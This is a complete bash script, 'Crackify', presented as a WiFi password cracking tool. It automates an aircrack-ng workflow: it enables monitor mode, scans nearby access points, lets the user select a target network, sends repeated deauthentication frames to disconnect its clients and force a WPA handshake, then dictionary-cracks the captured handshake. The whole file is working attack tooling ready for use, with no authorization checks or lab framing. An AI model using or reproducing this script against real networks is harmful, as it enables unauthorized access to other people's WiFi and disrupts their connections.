#!/bin/bash
# ============================================================
#  CRACKIFY - Shashwat Mishra
#  Usage: sudo ./tool.sh
# ============================================================

# ---------- Config ----------
CAPTURE_DIR="$HOME/captured_handshakes"
SCAN_DIR="/tmp/scan_tmp"
LOG_FILE="$HOME/airgeddon_lite.log"
mkdir -p "$CAPTURE_DIR" "$SCAN_DIR"
: > "$LOG_FILE"

# ---------- Colors ----------
RED='\033[0;31m'; GRN='\033[0;32m'; YEL='\033[1;33m'
CYN='\033[0;36m'; BOLD='\033[1m'; NC='\033[0m'

# ---------- Global State ----------
ORIG_IFACE=""
MON_IFACE=""
MONITOR_ON=0
AIR_PID=""

# ============================================================
#  Helpers
# ============================================================
log() { echo "[$(date '+%H:%M:%S')] $*" >> "$LOG_FILE"; }
pause() { echo; read -rp "Press Enter to continue..." _; }

require_root() {
    if [[ $EUID -ne 0 ]]; then
        echo -e "${RED}[!] Run as root: sudo $0${NC}"; exit 1
    fi
}

check_deps() {
    local missing=()
    for t in airmon-ng airodump-ng aireplay-ng aircrack-ng iw awk; do
        command -v "$t" >/dev/null 2>&1 || missing+=("$t")
    done
    if (( ${#missing[@]} )); then
        echo -e "${RED}[!] Missing tools: ${missing[*]}${NC}"
        echo "Install: sudo apt install aircrack-ng iw"
        exit 1
    fi
}

detect_interface() {
    for ifc in $(ls /sys/class/net); do
        if [[ -d /sys/class/net/$ifc/wireless ]]; then
            ORIG_IFACE="$ifc"; return 0
        fi
    done
    return 1
}

stop_air_processes() {
    pkill -f airodump-ng 2>/dev/null
    pkill -f aireplay-ng 2>/dev/null
    sleep 0.3
}

# ============================================================
#  Cleanup
# ============================================================
cleanup() {
    echo -e "\n${YEL}[*] Cleaning up...${NC}"
    stop_air_processes
    if [[ $MONITOR_ON -eq 1 && -n "$MON_IFACE" ]]; then
        airmon-ng stop "$MON_IFACE" >/dev/null 2>&1
    fi
    airmon-ng stop "${ORIG_IFACE}mon" >/dev/null 2>&1
    if [[ -n "$ORIG_IFACE" ]] && [[ -d /sys/class/net/$ORIG_IFACE ]]; then
        ip link set "$ORIG_IFACE" down 2>/dev/null
        iw dev "$ORIG_IFACE" set type managed 2>/dev/null
        ip link set "$ORIG_IFACE" up 2>/dev/null
        systemctl restart NetworkManager >/dev/null 2>&1 || true
        systemctl restart wpa_supplicant >/dev/null 2>&1 || true
    fi
    echo -e "${GRN}[+] Interface restored to managed mode.${NC}"
    log "Cleanup complete"
    exit 0
}
trap cleanup SIGINT SIGTERM EXIT

# ============================================================
#  Option 1: Enable monitor mode
# ============================================================
enable_monitor() {
    clear
    echo -e "${CYN}=== Enable Monitor Mode ===${NC}"
    if [[ $MONITOR_ON -eq 1 ]]; then
        echo -e "${YEL}[*] Already in monitor mode: $MON_IFACE${NC}"; pause; return
    fi
    echo "[*] Killing interfering processes..."
    airmon-ng check kill >/dev/null 2>&1
    echo "[*] Starting monitor mode on $ORIG_IFACE..."
    local out
    out=$(airmon-ng start "$ORIG_IFACE" 2>&1)
    
    MON_IFACE=$(echo "$out" | grep -oP 'monitor mode (enabled|vif enabled) on \K\S+' | head -n1)
    [[ -z "$MON_IFACE" ]] && MON_IFACE=$(iw dev | awk '/Interface/{i=$2} /type monitor/{print i}' | head -n1)
    [[ -z "$MON_IFACE" ]] && MON_IFACE="${ORIG_IFACE}mon"
    
    if [[ -d /sys/class/net/$MON_IFACE ]]; then
        MONITOR_ON=1
        echo -e "${GRN}[+] Monitor interface: $MON_IFACE${NC}"
        log "Monitor mode ON: $MON_IFACE"
    else
        echo -e "${RED}[!] Failed to enable monitor mode.${NC}"
    fi
    pause
}

# ============================================================
#  Option 2: Disable monitor mode
# ============================================================
disable_monitor() {
    clear
    echo -e "${CYN}=== Disable Monitor Mode ===${NC}"
    if [[ $MONITOR_ON -eq 0 ]]; then
        echo -e "${YEL}[*] Not currently in monitor mode.${NC}"; pause; return
    fi
    stop_air_processes
    airmon-ng stop "$MON_IFACE" >/dev/null 2>&1
    if [[ ! -d /sys/class/net/$ORIG_IFACE ]] && [[ -d /sys/class/net/${ORIG_IFACE}mon ]]; then
        airmon-ng stop "${ORIG_IFACE}mon" >/dev/null 2>&1
    fi
    ip link set "$ORIG_IFACE" down 2>/dev/null
    iw dev "$ORIG_IFACE" set type managed 2>/dev/null
    ip link set "$ORIG_IFACE" up 2>/dev/null
    systemctl restart NetworkManager >/dev/null 2>&1 || true
    MONITOR_ON=0; MON_IFACE=""
    echo -e "${GRN}[+] Interface $ORIG_IFACE returned to managed mode.${NC}"
    pause
}

# ============================================================
#  Option 3: Scan & capture handshake
# ============================================================
scan_and_capture() {
    clear
    echo -e "${CYN}=== Scan & Capture Handshake ===${NC}"
    if [[ $MONITOR_ON -eq 0 ]]; then
        echo -e "${RED}[!] Enable monitor mode first (option 1).${NC}"; pause; return
    fi

    trap 'scan_interrupted=1' SIGINT
    scan_interrupted=0
    rm -f "$SCAN_DIR"/scan-*

    echo -e "${YEL}[*] Opening a new terminal window for scanning...${NC}"
    echo -e "${YEL}[*] Close the new window or press Ctrl+C inside it to stop scanning.${NC}"
    sleep 2

    # --- NEW: Spawn a new terminal window for airodump-ng ---
    local cmd="airodump-ng --output-format csv -w $SCAN_DIR/scan $MON_IFACE; echo; echo 'Scan stopped. You can close this window.'; sleep 3"
    
    # Try common terminal emulators
    if command -v gnome-terminal >/dev/null; then
        gnome-terminal --maximize -- bash -c "$cmd"
    elif command -v xfce4-terminal >/dev/null; then
        xfce4-terminal --maximize -e "bash -c '$cmd'"
    elif command -v konsole >/dev/null; then
        konsole --fullscreen -e bash -c "$cmd"
    elif command -v xterm >/dev/null; then
        xterm -maximized -e bash -c "$cmd"
    else
        # Fallback to current terminal if no new terminal is found
        echo -e "${RED}[!] Could not find a terminal emulator to spawn a new window.${NC}"
        echo -e "${YEL}[*] Running in current window. Maximize your window and press Ctrl+- to zoom out.${NC}"
        airodump-ng --output-format csv -w "$SCAN_DIR/scan" "$MON_IFACE"
    fi

    # Wait for the user to finish scanning (detect when airodump-ng stops)
    while pgrep -f "airodump-ng.*$MON_IFACE" > /dev/null || [[ $scan_interrupted -eq 1 ]]; do
        if [[ $scan_interrupted -eq 1 ]]; then
            pkill -f "airodump-ng.*$MON_IFACE" 2>/dev/null
            break
        fi
        sleep 1
    done
    trap - SIGINT
    sleep 1

    local csv; csv=$(ls "$SCAN_DIR"/scan-*.csv 2>/dev/null | head -n1)
    if [[ -z "$csv" || ! -s "$csv" ]]; then
        echo -e "${RED}[!] No scan results found.${NC}"; pause; return
    fi

    # -- ROBUST PARSING PHASE --
    echo
    echo -e "${BOLD}Available Access Points:${NC}"
    printf "%-4s %-18s %-4s %-4s %s\n" "No." "BSSID" "CH" "PWR" "ESSID"
    printf "%-4s %-18s %-4s %-4s %s\n" "---" "------------------" "----" "----" "------------------------------"

    local -a BSSIDS CHANS ESSIDS
    local i=0
    
    while IFS='|' read -r bssid channel pwr essid; do
        bssid=$(echo "$bssid" | tr -d ' \r"')
        channel=$(echo "$channel" | tr -d ' \r"')
        pwr=$(echo "$pwr" | tr -d ' \r"')
        
        essid=$(echo "$essid" | sed 's/^[[:space:]]*//;s/[[:space:]]*$//' | tr -d '\r"')
        
        [[ "$bssid" =~ ^[0-9A-Fa-f]{2}(:[0-9A-Fa-f]{2}){5}$ ]] || continue
        [[ -z "$channel" || "$channel" == "-1" ]] && continue
        
        [[ -z "$essid" || "$essid" == "<length:  0>" ]] && essid="[Hidden]"
        
        ((i++))
        BSSIDS[i]="$bssid"; CHANS[i]="$channel"; ESSIDS[i]="$essid"
        
        printf "%-4s %-18s %-4s %-4s %s\n" "$i" "$bssid" "$channel" "$pwr" "$essid"
    done < <(awk -F',' '/BSSID/,/Station MAC/ {
        if ($1 ~ /^[0-9A-Fa-f]{2}:[0-9A-Fa-f]{2}:[0-9A-Fa-f]{2}:[0-9A-Fa-f]{2}:[0-9A-Fa-f]{2}:[0-9A-Fa-f]{2}$/) {
            essid = $14
            for (j=15; j<=NF; j++) { essid = essid "," $j }
            print $1 "|" $4 "|" $9 "|" essid
        }
    }' "$csv")

    if (( i == 0 )); then
        echo -e "${RED}[!] No APs parsed. Press Enter to return.${NC}"; pause; return
    fi

    local pick
    read -rp "Select target number: " pick
    if ! [[ "$pick" =~ ^[0-9]+$ ]] || (( pick < 1 || pick > i )); then
        echo -e "${RED}Invalid selection.${NC}"; pause; return
    fi

    local BSSID="${BSSIDS[$pick]}"
    local CHAN="${CHANS[$pick]}"
    local ESSID="${ESSIDS[$pick]}"
    
    [[ "$ESSID" == "[Hidden]" ]] && ESSID="Hidden_$pick"
    ESSID=$(echo "$ESSID" | tr -c 'A-Za-z0-9._-' '_')

    local outf="$CAPTURE_DIR/$ESSID"
    echo
    echo -e "${YEL}[*] Target: $ESSID ($BSSID) ch $CHAN${NC}"
    echo "[*] Capturing... A deauth will be sent to force handshake."
    echo "[*] Watch for 'WPA handshake' message. Auto-stops when found."

    trap 'cap_interrupted=1' SIGINT
    local cap_interrupted=0
    airodump-ng --bssid "$BSSID" -c "$CHAN" -w "$outf" --output-format cap "$MON_IFACE" \
        >/dev/null 2>&1 &
    AIR_PID=$!

    sleep 4
    for _ in 1 2 3; do
        aireplay-ng --deauth 5 -a "$BSSID" "$MON_IFACE" >/dev/null 2>&1
        sleep 5
        if ls "$outf"-*.cap >/dev/null 2>&1; then
            if aircrack-ng "$outf"-*.cap 2>/dev/null | grep -q "1 handshake"; then
                echo -e "${GRN}[+] Handshake captured!${NC}"
                break
            fi
        fi
        [[ $cap_interrupted -eq 1 ]] && break
    done

    kill -INT $AIR_PID 2>/dev/null; wait $AIR_PID 2>/dev/null
    AIR_PID=""
    trap - SIGINT

    local src; src=$(ls "$outf"-*.cap 2>/dev/null | head -n1)
    if [[ -n "$src" ]]; then
        mv -f "$src" "$CAPTURE_DIR/$ESSID.cap"
        rm -f "$outf"-*.csv "$outf"-*.kismet.* "$outf"-*.netxml 2>/dev/null
        echo -e "${GRN}[+] Saved: $CAPTURE_DIR/$ESSID.cap${NC}"
        log "Handshake saved: $ESSID.cap"
    else
        echo -e "${RED}[!] No capture file produced.${NC}"
    fi
    pause
}

# ============================================================
#  Option 4: Crack a captured file
# ============================================================
crack_capture() {
    clear
    echo -e "${CYN}=== Crack Captured Handshake ===${NC}"
    local -a FILES=()
    local i=0
    while IFS= read -r f; do
        ((i++)); FILES[i]="$f"
        printf "  %d) %s\n" "$i" "$(basename "$f")"
    done < <(ls -1 "$CAPTURE_DIR"/*.cap 2>/dev/null)

    if (( i == 0 )); then
        echo -e "${RED}[!] No .cap files in $CAPTURE_DIR${NC}"; pause; return
    fi

    local pick
    read -rp "Select file number: " pick
    if ! [[ "$pick" =~ ^[0-9]+$ ]] || (( pick < 1 || pick > i )); then
        echo -e "${RED}Invalid selection.${NC}"; pause; return
    fi
    local target="${FILES[$pick]}"

    local wl
    read -rp "Wordlist path (e.g. /usr/share/wordlists/rockyou.txt): " wl
    if [[ ! -f "$wl" ]]; then
        echo -e "${RED}[!] Wordlist not found.${NC}"; pause; return
    fi
    
    local wl_use="$wl"
    if [[ "$wl" == *.gz ]]; then
        wl_use="/tmp/wordlist_unzipped.txt"
        echo "[*] Decompressing wordlist..."
        gunzip -c "$wl" > "$wl_use"
    fi

    echo
    echo "[*] Cracking $(basename "$target") ... (Ctrl+C returns to menu)"
    trap 'crack_interrupted=1' SIGINT
    local crack_interrupted=0

    aircrack-ng -w "$wl_use" "$target" &
    local cpid=$!
    while kill -0 $cpid 2>/dev/null; do
        [[ $crack_interrupted -eq 1 ]] && { kill -INT $cpid 2>/dev/null; break; }
        sleep 1
    done
    wait $cpid 2>/dev/null
    trap - SIGINT

    [[ "$wl" == *.gz && -f "$wl_use" ]] && rm -f "$wl_use"
    echo
    echo -e "${YEL}[*] Cracking stopped/completed.${NC}"
    pause
}

# ============================================================
#  Main Menu
# ============================================================
main_menu() {
    while true; do
        clear
        echo -e "${BOLD}${CYN}╔══════════════════════════════════════════╗${NC}"
        echo -e "${BOLD}${CYN}║  Crackify - WiFi Password Cracking Tool  ║${NC}"
        echo -e "${BOLD}${CYN}║                        -Shashwat Mishra  ║${NC}"
        echo -e "${BOLD}${CYN}╚══════════════════════════════════════════╝${NC}"
        echo -e "  Interface : ${GRN}${ORIG_IFACE}${NC}"
        if [[ $MONITOR_ON -eq 1 ]]; then
            echo -e "  Monitor   : ${GRN}${MON_IFACE}${NC} (ON)"
        else
            echo -e "  Monitor   : ${RED}OFF${NC}"
        fi
        echo -e "  Captures  : ${CYN}$CAPTURE_DIR${NC}"
        echo "---------------------------------------------"
        echo "  1) Enable monitor mode"
        echo "  2) Disable monitor mode"
        echo "  3) Scan & capture handshake"
        echo "  4) Crack the captured handshake"
        echo "  5) Exit (restores managed mode)"
        echo "---------------------------------------------"
        read -rp "  Choose [1-5]: " choice
        case "$choice" in
            1) enable_monitor ;;
            2) disable_monitor ;;
            3) scan_and_capture ;;
            4) crack_capture ;;
            5) cleanup ;;
            *) echo -e "${RED}Invalid option.${NC}"; sleep 1 ;;
        esac
    done
}

# ============================================================
#  Entry Point
# ============================================================
require_root
check_deps
if ! detect_interface; then
    echo -e "${RED}[!] No wireless interface detected.${NC}"; exit 1
fi
log "Started. Wireless interface: $ORIG_IFACE"
main_menu

